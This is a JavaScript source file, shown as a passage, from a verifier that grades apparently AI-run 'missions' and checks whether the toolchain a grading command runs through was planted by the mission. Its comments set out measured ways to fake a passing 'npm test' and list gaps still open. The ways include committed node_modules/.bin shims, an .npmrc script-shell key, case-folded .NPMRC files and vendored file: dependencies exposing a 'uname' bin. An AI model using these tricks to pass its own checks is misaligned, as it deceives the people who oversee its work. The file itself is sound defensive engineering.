 * ways it can be wrong, and the caller turns `null` into a refusal.
 */
export function reviveToolchainBaseline(record) {
  if (!record || record.v !== 1) return null;
  if (!Array.isArray(record.shadows) || !Array.isArray(record.dirs) || !Array.isArray(record.names)) return null;
  // A dirs/names pair of different lengths is a record this build did not
  // write. Reviving the overlap would produce a baseline that looks complete
  // and is not, and a silently short index accuses; refuse instead.
  if (record.dirs.length !== record.names.length) return null;
  let shadows;
  try { shadows = new Map(record.shadows); }
  catch { return null; }          // not pair-shaped: `new Map` throws
  const resolved = new Map();
  for (let i = 0; i < record.dirs.length; i++) {
    const dir = record.dirs[i];
    const names = record.names[i];
    if (typeof dir !== "string" || !Array.isArray(names)) return null;
    for (const name of names) resolved.set(name, `${dir}/${name}`);
  }
  if (Array.isArray(record.odd)) {
    for (const pair of record.odd) {
      if (!Array.isArray(pair) || pair.length !== 2) return null;
      resolved.set(pair[0], pair[1]);
    }
  }
  shadows.resolved = resolved;
  shadows.origin = "mission";
  return shadows;
}

/**
 * Which provenances of a baseline `verify()` will grade a `run` predicate
 * against. Everything else — including a value it has never heard of, so a
 * typo refuses rather than trusts — downgrades a command PASS to INCONCLUSIVE.
 *
 *   live      captured by this process, in this process. True by construction.
 *   mission   read back out of the mission's own ledger, sealed before any
 *             participant had run. The whole point of the seal.
 *
 * An ABSENT origin keeps the pre-2026-08-31 behaviour (trusted), because a
 * hand-built Map from a caller that predates this concept says nothing either
 * way, and turning those into refusals is a change to callers this fix has no
 * business changing. Every producer inside this runtime stamps one.
 */
const TRUSTED_BASELINE_ORIGINS = new Set(["live", "mission"]);

/** Why a baseline is not the mission's, in the words the verdict will carry. */
const UNTRUSTED_BASELINE_REASON = {
  late: "the mission had already executed by the time any baseline was sealed, so the earliest scan available"
    + " was taken with whatever the participant had already put on PATH",
  unrecoverable: "the baseline this mission sealed cannot be read back",
  unsealed: "this mission never sealed a baseline, and this process could not seal one",
  oversize: "this machine's PATH produced a baseline too large for one ledger record, so nothing durable was"
    + " sealed and no later process can be handed the toolchain this mission began with",
};

/** Shadows that are NEW or REWRITTEN since the baseline — i.e. mission-made. */
export function tamperedShadows(baseline, current = shadowingBinaries()) {
  const bad = [];
  for (const [name, cur] of current) {
    const base = baseline.get(name);
    if (!base) { bad.push({ name, path: cur.path, why: "appeared during the mission" }); continue; }
    // CONTENT FIRST, and content is the only field that can clear a file on its
    // own. Two hashes that agree mean the bytes that will execute are the bytes
    // the baseline measured, whatever the timestamps say — so a `touch` on an
    // unmodified wrapper is not a finding, which keeps the guard precise.
    //
    // Every other field is compared only when BOTH sides carry it: a baseline
    // captured by an older build has no `sha`, no `ctimeMs`, no `ino`, and
    // comparing those against `undefined` would flag every honest wrapper on the
    // machine. `path` and `mtimeMs` have always been there.
    const both = (k) => base[k] !== undefined && base[k] !== null && cur[k] !== undefined && cur[k] !== null;
    const sameBytes = both("sha") && base.sha === cur.sha;
    const changed = base.path !== cur.path || (!sameBytes && (
      base.mtimeMs !== cur.mtimeMs
      || (both("sha") && base.sha !== cur.sha)
      || (both("ctimeMs") && base.ctimeMs !== cur.ctimeMs)
      || (both("size") && base.size !== cur.size)
      || (both("ino") && base.ino !== cur.ino)));
    if (changed) {
      bad.push({
        name,
        path: cur.path,
        why: both("sha") && base.sha !== cur.sha
          ? "was rewritten during the mission (its content no longer hashes to what the baseline measured)"
          : "was rewritten during the mission",
      });
    }
  }
  return bad;
}

/**
 * Tools a `run` predicate resolved to something other than what the word meant
 * when the mission began.
 *
 * ── 2026-08-31. THE GUARD ABOVE ONLY KNOWS `/usr/bin`. ─────────────────────
 *
 * `systemCommandNames()` is the set of names in /usr/bin, /bin, /usr/sbin and
 * /sbin. On this machine `node` and `npm` are in none of them — they come from
 * nvm or Homebrew — so a shim called `node` shadows nothing the guard can name
 * and is never looked at. `stwin init` writes `npm test` as the default check
 * for every Node repository this product grades. Measured: an unsatisfiable
 * `node -e …` contract PASSED on a planted `node`, with `tamperedShadows()`
 * returning `[]`.
 *
 * This asks the narrower, exact question instead, and only about the words the
 * contract's own predicates use: `runCommand` now resolves argv[0] to an
 * absolute path before executing it (src/command.js), so the answer is a fact
 * and not a guess, and the baseline's `resolved` index says where that word
 * pointed before the participant ran.
 *
 * Precision, deliberately: nothing is said about the thousand other executables
 * on PATH. A `brew install` during a long mission moves none of the words a
 * contract names, so it flags nothing — the same scoping argument the 2026-08-25
 * guard makes for itself.
 *
 * @param {Map & {resolved?: Map<string,string>}} baseline
 * @param {Array<{name: string, abs: string|null, found: boolean}>} tools
 * @returns {Array<{name: string, was: string|null, now: string}>}
 */
function movedTools(baseline, tools) {
  const index = baseline?.resolved;
  if (!index || !tools?.length) return [];
  const moved = [];
  for (const t of tools) {
    if (!t.found || !t.abs) continue;      // unresolved is the spawn's own ENOENT
    const was = index.get(t.name) ?? null;
    // See the note in `shadowingBinaries`: the index is readdir-only, so an
    // entry that is not an executable file was never what this word resolved
    // to, and a mismatch against it is an artefact of the cheap scan rather
    // than a movement. No opinion, rather than a wrong one.
    if (was && !isExecutableFile(was)) continue;
    // A path-form argv[0] (`./x`, `/usr/bin/x`) was never a PATH lookup, so
    // there is nothing for the index to have an opinion about. Containment
    // already covered the in-repo half of that case, in src/command.js.
    if (t.name.includes("/")) continue;
    if (was === t.abs) continue;
    moved.push({ name: t.name, was, now: t.abs });
  }
  return moved;
}

/**
 * Executables and runner configuration the MISSION put inside the repository,
 * where the runner the contract names will find them.
 *
 * ── 2026-08-31. THE SHIM THAT NEVER LEAVES THE REPOSITORY. ─────────────────
 *
 * Everything the 2026-08-25 finding contains is about the operator's machine,
 * and its "actual fix" — verify under a uid that cannot write the operator's
 * PATH — does not reach this at all. `npm run` prepends `<cwd>/node_modules/
 * .bin` to the PATH of the script it launches, and `.npmrc`'s `script-shell`
 * replaces the shell it launches it with. Both travel INSIDE HEAD. The clean
 * checkout is what delivers them, faithfully, under whatever uid verifies.
 *
 * BOTH WERE LIVE VECTORS AT HEAD ON 2026-08-31, measured on this machine (node
 * v22.22.0, npm 10.9.4, darwin 25.2.0), each an unsatisfiable `npm test`
 * contract reporting PASS with every existing guard in place and silent:
 *
 *   committed `node_modules/.bin/uname`     control FAIL → planted PASS
 *   committed `.npmrc` `script-shell=`      control FAIL → planted PASS,
 *                                           output "ok - 1 check passed"
 *
 * In both, `scripts.test` is left byte-identical so `predicateRedefined()` has
 * nothing to compare, `process.env.PATH` is untouched, `tamperedShadows()`
 * returns `[]`, and `inferInstall` returns null because `node_modules` already
 * exists — so npm never installs over the plant either. And this is the DEFAULT
 * path, not an edge: `src/init.js` writes `run: "npm test"` as the check for
 * every Node repository this product grades.
 *
 * The participant plane sees only half of it, which is why the verifier has to
 * see both: `.npmrc` is on `PROTECTED` in hooks/lib.mjs, so a mission writing it
 * at least trips the tripwire there. `node_modules/.bin/` is on no list in that
 * file at all.
 *
 * THE HONEST RULE, and why it is provenance and not the directory name.
 *
 * `node_modules/.bin` is not suspicious — it is where every installed CLI lives,
 * and `setupCheckout` above exists precisely so that `npm ci` can create it. The
 * install path must keep working: a verifier that cannot install dependencies
 * reports correct work as wrong, which is the 2026-08-21 misgrade this file
 * already fixed once and may not reintroduce. So the question is not WHERE the
 * entry is, it is WHO PUT IT THERE, and git answers that exactly:
 *
 *   npm made it        an untracked symlink into a package the manifest
 *                      declares. `node_modules` is gitignored in every ordinary
 *                      repository, and the install runs AFTER the checkout, so
 *                      it is in neither HEAD nor the diff. Never flagged.
 *   the mission made it it is in HEAD. It arrived with `git worktree`, before
 *                      npm ran at all, and `git` can say so in one call.
 *
 * And when a base revision is known the question is sharper still — was it
 * added or changed DURING THE MISSION — so a repository that legitimately
 * vendors its `node_modules` into git is the repository as the mission found it
 * and is trusted, for the same reason the developer's long-standing
 * `~/.local/bin` wrapper above is trusted. Without a base revision this runtime
 * cannot tell the two apart, and then the tracked set is the answer: not knowing
 * who supplied the grader is not the same as knowing nobody did.
 *
 * The verdict is INCONCLUSIVE, never FAIL. Nothing here says the work is wrong.
 * It says this verifier did not measure it against a toolchain the mission does
 * not control, which is a different sentence and the only true one.
 *
 * WHAT IS NOT COVERED, by name, so nobody reads a clean result as more than it
 * is: only the npm family's two mechanisms are known here. A `Makefile` that
 * puts a committed directory on its recipes' PATH, a `tox.ini`, a committed
 * `.venv/bin`, a `pytest` plugin auto-loaded from the tree — each is the same
 * class and none is detected. The general case is not solvable by enumeration;
 * it is solvable by verifying somewhere the mission's bytes cannot reach, which
 * is direction 3 of the finding. The CTO direction of 2026-10-03 (decisions
 * delegated by the founder that day) is to close the out-of-repository half of
 * the class that way; it is NOT built — see the finding's UPDATE 2026-10-03
 * for what exists and what does not.
 *
 * SPELLING, 2026-10-03: `rx` is the fast path, not the definition. A path
 * whose directory the VOLUME resolves to `.npmrc` or `node_modules/.bin` is
 * the same role (`committedToolRole`): `.NPMRC`, `node_modules/.BIN`,
 * `Node_Modules/.bin` on APFS, at the root or nested (`pkg/NODE_MODULES/.BIN`).
 * A `node_modules` reached through a committed directory link is matched only
 * at the checkout root and at the package directory two levels above the
 * path's directory — deeper link chains are not walked.
 */
const COMMITTED_TOOL_PATHS = [
  { role: "bin", rx: /(^|\/)node_modules\/\.bin\/[^/]+$/, rxAnyCase: /(^|\/)node_modules\/\.bin\/[^/]+$/i, why: "npm run prepends node_modules/.bin to the PATH of the script it launches" },
  { role: "npmrc", rx: /(^|\/)\.npmrc$/, rxAnyCase: /(^|\/)\.npmrc$/i, why: "npm reads .npmrc for the shell it launches scripts with" },
];

/**
 * The largest git path listing the committed-tool guards will read: 64 MB, the
 * figure `checkoutState` has always used. `verify()`'s `guardListingMaxBuffer`
 * may only LOWER it (`guardListingLimit`) — a smaller limit can only make a
 * guard refuse, never make it look away — and it exists so a test can reach the
 * overflow branch a repository with a huge tree reaches for real.
 */
const GUARD_LISTING_MAX_BUFFER = 64 * 1024 * 1024;
function guardListingLimit(v) {
  const n = Number(v);
  return Number.isFinite(n) && n >= 1 ? Math.min(Math.floor(n), GUARD_LISTING_MAX_BUFFER) : GUARD_LISTING_MAX_BUFFER;
}

/** `.npmrc` keys that decide which code npm executes, rather than what it fetches. */
const NPMRC_EXEC_KEYS = /^\s*(script-shell|shell|node-options|globalconfig|userconfig|ignore-scripts)\s*=/im;

/**
 * THE PATHS THIS MISSION IS ANSWERABLE FOR, as git sees them — the diff since
 * the mission began when a base revision is known, and everything HEAD tracks
 * when it is not.
 *
 * `null` means THE QUESTION COULD NOT BE ASKED, and it is a distinct return
 * from the empty list on purpose: two callers below both need to tell "git says
 * the mission touched nothing" from "git did not answer", and an empty array
 * collapses them.
 *
 * `maxBuffer`, 2026-09-01: the call had Node's 1 MB default, and
 * `git ls-tree -r --name-only HEAD` on a large repository exceeds that and
 * THROWS — which landed in the `catch` below and turned the guard off silently,
 * on exactly the repositories with the most places to hide a tool. `checkoutState`
 * already passes 64 MB for the identical call; this now matches it.
 */
function missionPaths(repo, baseRev, rev, maxBuffer = GUARD_LISTING_MAX_BUFFER) {
  return missionPathListing(repo, baseRev, rev, maxBuffer).paths;
}

/**
 * `missionPaths` with the reason it has none, 2026-10-03.
 *
 * `-z`, because without it git C-quotes every path holding a byte outside
 * printable ASCII (`core.quotepath`, on by default): the mission's
 * `node_modules/.bin/chécker` came back as `"node_modules/.bin/ch\303\251cker"`,
 * the leading quote defeated `(^|/)node_modules/.bin/`, and an unsatisfiable
 * contract graded PASS (test/attack/a-committed-tool-guard-that-could-not-look-
 * does-not-say-clean.test.js, measured against 74b4103). With `-z` a path is its
 * raw bytes, so nothing is trimmed either: a trailing space is part of a name.
 *
 * `overflow` is not "git did not answer". A listing larger than `maxBuffer`
 * means git answered and the answer was too long to read — on exactly the
 * repositories with the most places to hide a tool — so the caller fails CLOSED
 * on it, where it stays open (and says so) on a git that threw.
 *
 * @returns {{paths: string[]|null, overflow: boolean, why: string|null}}
 */
function missionPathListing(repo, baseRev, rev, maxBuffer = GUARD_LISTING_MAX_BUFFER) {
  const args = baseRev
    ? ["diff", "--name-only", "-z", `${baseRev}..${rev}`]
    : ["ls-tree", "-r", "-z", "--name-only", rev];
  try {
    const paths = verifierGit(repo, args,
      { encoding: "utf8", maxBuffer, stdio: ["ignore", "pipe", "ignore"] })
      .split("\0").filter(Boolean);
    return { paths, overflow: false, why: null };
  } catch (err) {
    const overflow = listingOverflowed(err);
    return { paths: null, overflow,
      why: `\`git ${args.slice(0, 3).join(" ")}\` ${overflow ? `printed more than ${maxBuffer} bytes and could not be read` : `failed: ${err?.code || err?.message}`}` };
  }
}

/** Did `execFileSync` throw because the child printed more than `maxBuffer`? */
function listingOverflowed(err) {
  return err?.code === "ENOBUFS" || /maxBuffer/i.test(String(err?.message || ""));
}

/**
 * Where npm would look for each committed-tool role, asked of the VOLUME.
 *
 * APFS (this machine's) folds case and Unicode normalisation, so npm's
 * `open(".npmrc")` opens a committed `.NPMRC`, and the `node_modules/.bin` it
 * prepends to PATH is a committed `Node_Modules/.BIN` — measured 2026-10-03,
 * `script-shell=` in a committed `.NPMRC` ran the mission's shell for an
 * `npm test` whose script was `exit 1`, and it exited 0. The string regexes in
 * `COMMITTED_TOOL_PATHS` cannot see that, and no fold table is trusted: for a
 * path's directory, the canonical spelling is looked up IN THAT DIRECTORY and
 * an identity match (`dev`+`ino`) is the evidence. On a case-sensitive volume
 * the lookup misses and nothing is flagged — which is the truth there, since
 * npm misses too.
 *
 * Returns the matching entry of `COMMITTED_TOOL_PATHS`, `null` for none, or
 * `{blind}` when a lookup failed for a reason other than "no such entry" — a
 * probe that could not ask is not a probe that found nothing.
 */
function committedToolRole(checkout, p, ids) {
  for (const entry of COMMITTED_TOOL_PATHS) if (entry.rx.test(p)) return entry;
  const id = (abs, follow) => {
    const key = `${follow ? "s" : "l"}:${abs}`;
    if (ids.has(key)) return ids.get(key);
    let v;
    try { const st = follow ? statSync(abs) : lstatSync(abs); v = `${st.dev}:${st.ino}`; }
    catch (err) { v = (err?.code === "ENOENT" || err?.code === "ENOTDIR") ? null : { blind: `${err?.code || err?.message}` }; }
    ids.set(key, v);
    return v;
  };
  const dir = dirname(p);
  const full = join(checkout, p);
  // Round 3, 2026-10-03: an entry that is GONE has no inode to match, so a
  // HEAD-tracked `.NPMRC` deleted by the very shell it named got no role and
  // the guard said nothing about it. A path that is absent from the checkout
  // takes the role its name has in any ASCII case — the caller then asks HEAD
  // whether it was removed during grading. On a case-sensitive volume, where
  // npm would not have read it, the cost is an INCONCLUSIVE for a tracked file
  // that a graded command deleted — which `checkoutMutations` grades
  // INCONCLUSIVE anyway.
  const gone = id(full, false);
  if (gone === null) for (const entry of COMMITTED_TOOL_PATHS) if (entry.rxAnyCase.test(p)) return entry;
  const asNpmrc = id(join(checkout, dir, ".npmrc"), false);
  if (asNpmrc && typeof asNpmrc === "object") return { blind: `\`${join(dir, ".npmrc")}\` could not be looked up (${asNpmrc.blind})` };
  if (asNpmrc) {
    const self = id(full, false);
    if (self && typeof self === "object") return { blind: `\`${p}\` could not be looked up (${self.blind})` };
    if (self === asNpmrc) return COMMITTED_TOOL_PATHS.find((e) => e.role === "npmrc");
  }
  if (dir !== ".") {
    const here = id(join(checkout, dir), true);
    if (here && typeof here === "object") return { blind: `\`${dir}\` could not be looked up (${here.blind})` };
    if (here) {
      // The package whose `node_modules/.bin` this could be is the directory
      // TWO levels above `dir` (`pkg` for `pkg/Node_Modules/.BIN`). Until the
      // re-verification of 73c31d9 this read ONE level above, so every nested
      // spelling variant escaped and only the root fallback below caught one.
      for (const bin of [join(checkout, dirname(dirname(dir)), "node_modules", ".bin"), join(checkout, "node_modules", ".bin")]) {
        const nb = id(bin, true);
        if (nb && typeof nb === "object") return { blind: `\`${relative(checkout, bin)}\` could not be looked up (${nb.blind})` };
        if (nb === here) return COMMITTED_TOOL_PATHS.find((e) => e.role === "bin");
      }
    }
  }
  return null;
}

/**
 * Does HEAD track `p`? `true`, `false`, or `null` when git could not answer —
 * unlike `trackedAtHead`, whose `false` covers both, because the caller here
 * must not read "git failed" as "the mission deleted it".
 */
function trackedAt(repo, p, rev) {
  try {
    return verifierGit(repo, ["--literal-pathspecs", "ls-tree", "-z", "--name-only", rev, "--", p],
      { encoding: "utf8", maxBuffer: 1024 * 1024, stdio: ["ignore", "pipe", "ignore"] }).split("\0").includes(p);
  } catch { return null; }
}

/**
 * @returns {{found: Array<{path: string, why: string}>, blind: string|null}} —
 *   `blind` names a look that failed (an overflowed listing, a probe that
 *   errored for a reason other than ENOENT): the caller grades INCONCLUSIVE.
 *   A git that THREW (not overflowed) is still the stated fail-open below.
 */
function missionSuppliedTools(repo, checkout, baseRev, rev, maxBuffer = GUARD_LISTING_MAX_BUFFER, lockRemoved = null) {
  const listing = missionPathListing(repo, baseRev, rev, maxBuffer);
  // An OVERFLOW is not the case the paragraph below defends: git answered, and
  // the answer was longer than this verifier reads. Fail closed (2026-10-03).
  if (listing.overflow) return { found: [], blind: listing.why };
  const paths = listing.paths;
  if (!paths) {
    // FAIL CLOSED IS WRONG HERE, AND SO IS FAIL OPEN. A git call that threw
    // tells us nothing about the checkout, and a repository with no commits at
    // all reaches this on `ls-tree`. Returning [] is the optimistic default this
    // file names as a defect elsewhere — so it is stated rather than hidden: the
    // caller only downgrades on a POSITIVE finding, and an unreadable git is a
    // gap this comment records and the report cannot see. Making it INCONCLUSIVE
    // would refuse every verdict in a fresh repository.
    return { found: [], blind: null };
  }

  const found = [];
  const ids = new Map();
  const unread = [];
  for (const p of paths) {
    // Round 4: the exam lock (src/exam.js) removed this before anything ran —
    // no graded command read it, and its absence is the lock's, not theirs.
    if (lockRemoved && lockRemoved.has(p)) continue;
    const role = committedToolRole(checkout, p, ids);
    if (!role) continue;
    if (role.blind) { unread.push(role.blind); continue; }
    // `lstat` FIRST, for both roles (repair round, 2026-10-03). The entry is
    // asked about itself before anything follows it, and "absent" is only
    // "deleted by the mission" when HEAD agrees: a path HEAD tracks that the
    // clean checkout of HEAD no longer holds was removed DURING grading — by
    // the very command a planted shell or shim ran as.
    let st;
    try { st = lstatSync(join(checkout, p)); }
    catch (err) {
      if (err?.code !== "ENOENT") {
        unread.push(`\`${p}\` could not be inspected (${err?.code || err?.message})`);
        continue;
      }
      const atHead = trackedAt(repo, p, rev);
      if (atHead === false) continue;   // deleted by the mission: the diff names it, HEAD does not hold it
      if (atHead === null) { unread.push(`\`${p}\` is absent from the checkout and git could not say whether HEAD tracks it`); continue; }
      found.push({ path: p, why: `${role.why}, and the clean checkout of HEAD no longer holds it — it was removed while the commands that grade this mission ran` });
      continue;
    }
    if (role.role === "npmrc") {
      // A LINK is a finding whatever it points at now. npm read through it
      // when it ran; what it points at when this guard looks is a later fact,
      // and the target can be planted by a graded test and removed by the very
      // shell it names (the review's probe of a051fb8: a committed
      // `.npmrc -> .gen/npmrc`, dangling here, graded an unsatisfiable `npm
      // test` PASS). The cost, stated: a repository that commits `.npmrc` as a
      // link grades INCONCLUSIVE, never FAIL.
      if (st.isSymbolicLink()) {
        found.push({ path: p, why: `${role.why}, and it is a committed link — what npm read through it when the graded command ran is not what it points at now` });
        continue;
      }
      let body;
      try { body = readFileSync(join(checkout, p), "utf8"); }
      catch (err) {
        // It exists (lstat above) and could not be read: not clean.
        unread.push(`\`${p}\`, which npm reads as .npmrc, could not be read (${err?.code || err?.message})`);
        continue;
      }
      if (!NPMRC_EXEC_KEYS.test(body)) continue;   // `save-exact=true` is not a grader
    }
    // The bin role: an entry that exists is an entry npm's PATH lookup will
    // try — a committed link whose target is missing now included, since its
    // target can be planted by the very script being graded.
    found.push({ path: p, why: role.why });
  }
  return { found, blind: unread.length ? unread.slice(0, 4).join("; ") + (unread.length > 4 ? `; and ${unread.length - 4} more` : "") : null };
}

/**
 * ── 2026-09-01. THE INSTALL HANDS THE GRADER A BINARY, AND NEEDS NO SCRIPT. ─
 *
 * `missionSuppliedTools` above asks git who committed `node_modules/.bin/x`,
 * and its answer is exactly right about the question it asks. Measured on
 * 2026-09-01 (node v22.22.0, npm 10.9.4, darwin 25.2.0), in three shapes, each
 * an unsatisfiable `npm test` contract reporting **PASS** with every guard in
 * this file in place and silent — the mission commits two lines and one
 * 36-byte file:
 *
 *     package.json               "dependencies": { "tool": "file:vendor/tool" }
 *     vendor/tool/package.json   "bin": { "uname": "./uname.sh" }
 *     vendor/tool/uname.sh       #!/bin/sh
 *                                echo NotAnOperatingSystem
 *
 * `scripts.test` stays byte-identical to `baseRev`, so `predicateRedefined` has
 * nothing to compare. No script of any kind exists anywhere, so
 * `executableLocalPackages` returns `[]` — correctly, by its own documented
 * rule — and `--ignore-scripts`, already on both install commands, disarms
 * nothing, because nothing here IS a script. npm reads the `bin` field and
 * links it; `npm run` prepends `<cwd>/node_modules/.bin` to the PATH of the
 * script it launches; the contract's own `uname` resolves to the mission's
 * shell script. Add one `postinstall` key that never executes and the install
 * is refused — that one key is the distance between a gap and a missing
 * feature, and it is why this is a defect and not a wish.
 *
 * THE PROVENANCE RULE IS RIGHT ABOUT WHO RAN `ln -s` AND WRONG ABOUT WHO CHOSE
 * THE NAME AND THE BYTES. git is asked about `node_modules/.bin/uname`, an
 * untracked symlink npm made after the checkout, and answers "not mine".
 * NOBODY ASKS GIT ABOUT `vendor/tool/uname.sh`, which is tracked, and is in
 * `baseRev..HEAD`, and is the file the symlink points at. The difference
 * between this and the already-closed committed-`node_modules/.bin/uname`
 * vector is only WHICH PROCESS created the symlink, and that is not a security
 * property. Closed by commit `da26fa2` (2026-09-03), which is the record.
 *
 * THERE IS NO INCIDENT DOCUMENT, and this line used to cite one. Both of these
 * comments named `docs/INCIDENT-2026-09-01-a-second-false-pass.md` as the "full
 * record". Measured 2026-09-06: that file has never existed on any branch —
 * `git log --all --diff-filter=A -- <path>` is empty and no deletion of it
 * appears in history either, so it was promised and never written rather than
 * written and lost. A citation to a record that does not exist is worse than no
 * citation: it tells the next reader the analysis is somewhere else and lets
 * them stop looking. The commit above is real and diffable; the paragraphs here
 * are the analysis.
 *
 * ── TWO QUESTIONS, AND NEITHER SUBSUMES THE OTHER ──────────────────────────
 *
 * Both are asked, because each is blind to the whole of the other's vector and
 * shipping either alone would leave an escape one edit wide:
 *
 *   missionAuthoredTools()     WHOSE BYTES ARE THESE. Follows the link all the
 *   (provenance, name-blind)   way down and asks git about the TARGET. Catches
 *                              a bin whose name shadows nothing on any PATH —
 *                              a vendored `mycheck` that simply did not exist
 *                              at `baseRev` and now exits 0. Since 2026-09-02
 *                              it also asks the question one hop up — which
 *                              LOCAL EDGE npm was told to install `<pkg>` from
 *                              — so a committed TARBALL, whose bytes never
 *                              enter git at all, is caught by the edge even
 *                              though the target is untracked. Still blind to
 *                              bytes that were never the mission's: a registry
 *                              or `git+ssh:` dependency, deliberately, because
 *                              adding one is ordinary work.
 *
 *   shadowingInstalledTools()  WHAT NAME DID THE INSTALL PUT IN FRONT OF THE
 *   (name, provenance-blind)   RUNNER. Catches the registry package the first
 *                              half cannot see, because it
 *                              never asks where the bytes came from. Blind to
 *                              any name that is not a real command — which is
 *                              the enumeration trap `missionSuppliedTools`'
 *                              own closing paragraph warns about, and the
 *                              reason it is the SECOND question and not the
 *                              only one.
 *
 * ── THE ARMS THAT DECIDED IT, RUN BEFORE THIS WAS WRITTEN ──────────────────
 *
 * Eight repositories, one per row, `baseRev` known unless stated, contract
 * `npm test`, a live `shadowingBinaries()` baseline. The middle column is which
 * half fired, and it is the whole argument for shipping two:
 *
 *   vendored bin `stwin-grader-xyz`, shadows nothing   authored   INCONCLUSIVE
 *   committed TARBALL dep, bin `uname`, bytes land in
 *     untracked node_modules — git never saw them      shadowing  INCONCLUSIVE
 *   committed TARBALL dep whose bin shadows NOTHING
 *     — the intersection of the two rows around it,
 *     which was never a row until 2026-09-02, and
 *     which graded an unsatisfiable contract PASS      authored   INCONCLUSIVE
 *   bytes committed BEFORE baseRev, the mission adds
 *     only the `dependencies` line, name shadows
 *     nothing                                          authored   INCONCLUSIVE
 *   bytes AND dependency edge both predate baseRev,
 *     name shadows nothing                             neither    PASS  ← open
 *   monorepo vendoring a real CLI, mission does not
 *     touch it, satisfiable contract                   neither    PASS
 *   the same repository with NO baseRev                authored   INCONCLUSIVE
 *   local dependency with no `bin`, mission rewrites
 *     its bytes                                        neither    PASS
 *   no dependencies at all, ordinary green suite       neither    PASS
 *
 * Row 2 is why "follow the link" alone was not shipped: the tarball is one
 * committed file, needs no network and no publish, and walks straight through a
 * provenance-only guard. Rows 1 and 3 are why the name question alone was not
 * either. Row 4 is the hole, fed deliberately and named again below. Rows 5, 7
 * and 8 are the ones that must stay PASS, and did.
 *
 * ── WHY THE NAME QUESTION IS SCOPED TO SYSTEM COMMANDS. MEASURED. ──────────
 *
 * "Any entry whose name shadows something resolvable on the verifier's PATH"
 * was the obvious rule and it is the wrong one, and this is a measurement
 * rather than a guess. Corpus: every package tarball in this machine's npm
 * cache — 1503 manifests parsed, 121 declaring a `bin`, 77 distinct bin names.
 *
 *   against the 1260 names in /usr/bin,/bin,/usr/sbin,/sbin   0 collisions
 *   against the 1797 names on this operator's full PATH       2 collisions
 *                                                             (`shopify`, `stwin`)
 *
 * Both collisions are the same ordinary shape: a project that has a CLI as a
 * local dependency AND installed globally. Under the PATH-wide rule every such
 * repository grades INCONCLUSIVE forever, which is over-refusal wearing a
 * security hat. `shadowingBinaries` above scoped itself to system directories
 * for this reason and said so; this uses the same scope and now has the number.
 *
 * `RUNNER_SHADOW_NAMES` is the one addition, and it is small and argued rather
 * than a list that grew: `node` and `npm` are in no system directory on this
 * machine — `movedTools` above exists entirely because of that — and an npm
 * script's own body resolves them constantly. None of the 77 measured bin names
 * is one of them.
 *
 * ── WHAT THIS COSTS LEGITIMATE WORK, PLAINLY ───────────────────────────────
 *
 *   with a base revision   a monorepo that vendors a package with a real CLI is
 *                          UNTOUCHED unless the mission wrote that CLI's bytes
 *                          or newly pointed npm at the package. That is the
 *                          same scoping argument the provenance rule above
 *                          already makes for itself, and it is why the normal
 *                          path is quiet.
 *   without one            every tracked bin target counts, so a monorepo
 *                          verified with no `baseRev` grades INCONCLUSIVE. That
 *                          price is real and it is the same price
 *                          `missionSuppliedTools` already charges: not knowing
 *                          who supplied the grader is not the same as knowing
 *                          nobody did.
 *   either way             a repository whose dependency genuinely ships a bin
 *                          named after a system command cannot be graded by a
 *                          command that runs through npm. INCONCLUSIVE, never
 *                          FAIL — nothing here says the work is wrong.
 *
 * ── WHAT IS STILL OPEN, NAMED RATHER THAN IMPLIED ──────────────────────────
 *
 *   - a bin from a REGISTRY or `git+ssh:` dependency the mission newly added,
 *     whose name shadows nothing. The bytes are not the mission's, `npm i -D
 *     eslint` is the same shape, and flagging it would grade ordinary work
 *     INCONCLUSIVE forever. It is a supply-chain question and this verifier
 *     does not answer it.
 *   - a bin whose target was ALREADY tracked at `baseRev` AND whose local
 *     dependency edge already existed there. That is the repository as the
 *     mission found it, trusted deliberately, exactly like the developer's
 *     long-standing `~/.local/bin` wrapper above.
 *   - the edge added in a NESTED local package's manifest rather than the root
 *     one. `newLocalPackageDirs` reads the root manifest only; the recursive
 *     walk `executableLocalPackages` performs is the shape a fuller version
 *     would take, and it would have to be done at two revisions.
 *   - `<workspace>/node_modules/.bin`. Predicates run with `cwd: checkout`, so
 *     npm prepends the ROOT `.bin` and no other — the same sentence
 *     `RUNNER_TOOL_DIRS` below already makes, and claiming to check the rest
 *     would be a check that cannot fail.
 *   - every non-npm ecosystem. A `Makefile` that puts a committed directory on
 *     its recipes' PATH, a `tox.ini`, a committed `.venv/bin` — same class,
 *     none detected, and the general case is still not solvable by
 *     enumeration. It is solvable by verifying somewhere the mission's bytes
 *     cannot reach, which remains the founder's decision.
 */
const INSTALLED_TOOL_DIR = "node_modules/.bin";

/** The names an npm script resolves that no system directory on this machine holds. */
const RUNNER_SHADOW_NAMES = new Set(["node", "npm", "npx", "yarn", "pnpm", "bun"]);

/**
 * Every entry the install left in the checkout's `node_modules/.bin`, and where
 * each one ACTUALLY leads.
 *
 * `realpathSync` and not `readlinkSync`, and the difference is the whole fix:
 * npm links `.bin/uname` at a file inside `node_modules/<pkg>`, and for a
 * `file:` dependency `node_modules/<pkg>` is ITSELF a link back into the
 * repository. One hop lands in `node_modules`, where git has no opinion — which
 * is precisely the blindness this exists to remove.
 *
 * `ok: false` is a REFUSAL and not an empty answer. An absent `.bin` is the
 * ordinary case and says nothing; a `.bin` that is THERE and could not be read
 * is a different fact, and collapsing the two into one `continue` is the rule-11
 * shape this file has already been caught in three times — the check would stop
 * being a check exactly where somebody made it unreadable.
 *
 * @returns {{ok: true, root: string, entries: Array<{name: string, target: string|null, rel: string|null}>}
 *          | {ok: false, why: string}}
 */
function installedToolLinks(checkout) {
  let root;
  try { root = realpathSync(checkout); } catch { root = checkout; }
  let names;
  try { names = readdirSync(join(root, INSTALLED_TOOL_DIR)); }
  catch (err) {
    if (err?.code === "ENOENT" || err?.code === "ENOTDIR") return { ok: true, root, entries: [] };
    return { ok: false, why: `\`${INSTALLED_TOOL_DIR}\` in the clean checkout could not be read (${err?.code || (err && err.message)})` };
  }
  const entries = [];
  for (const name of names) {
    let target = null;
    // A dangling link resolves to nothing and therefore grades nothing. No
    // opinion is the honest answer, and it is the same rule `movedTools` above
    // applies to a baseline entry that is not an executable file.
    try { target = realpathSync(join(root, INSTALLED_TOOL_DIR, name)); } catch { target = null; }
    entries.push({
      name,
      target,
      rel: target && insideCheckout(root, target) ? relative(root, target) : null,
    });
  }
  return { ok: true, root, entries };
}

/**
 * The local package edges a manifest declares, as `name → directory relative to
 * the manifest's own directory` — or `null` when the manifest could not be read.
 *
 * Pure path arithmetic, deliberately: this is asked of a manifest at `baseRev`,
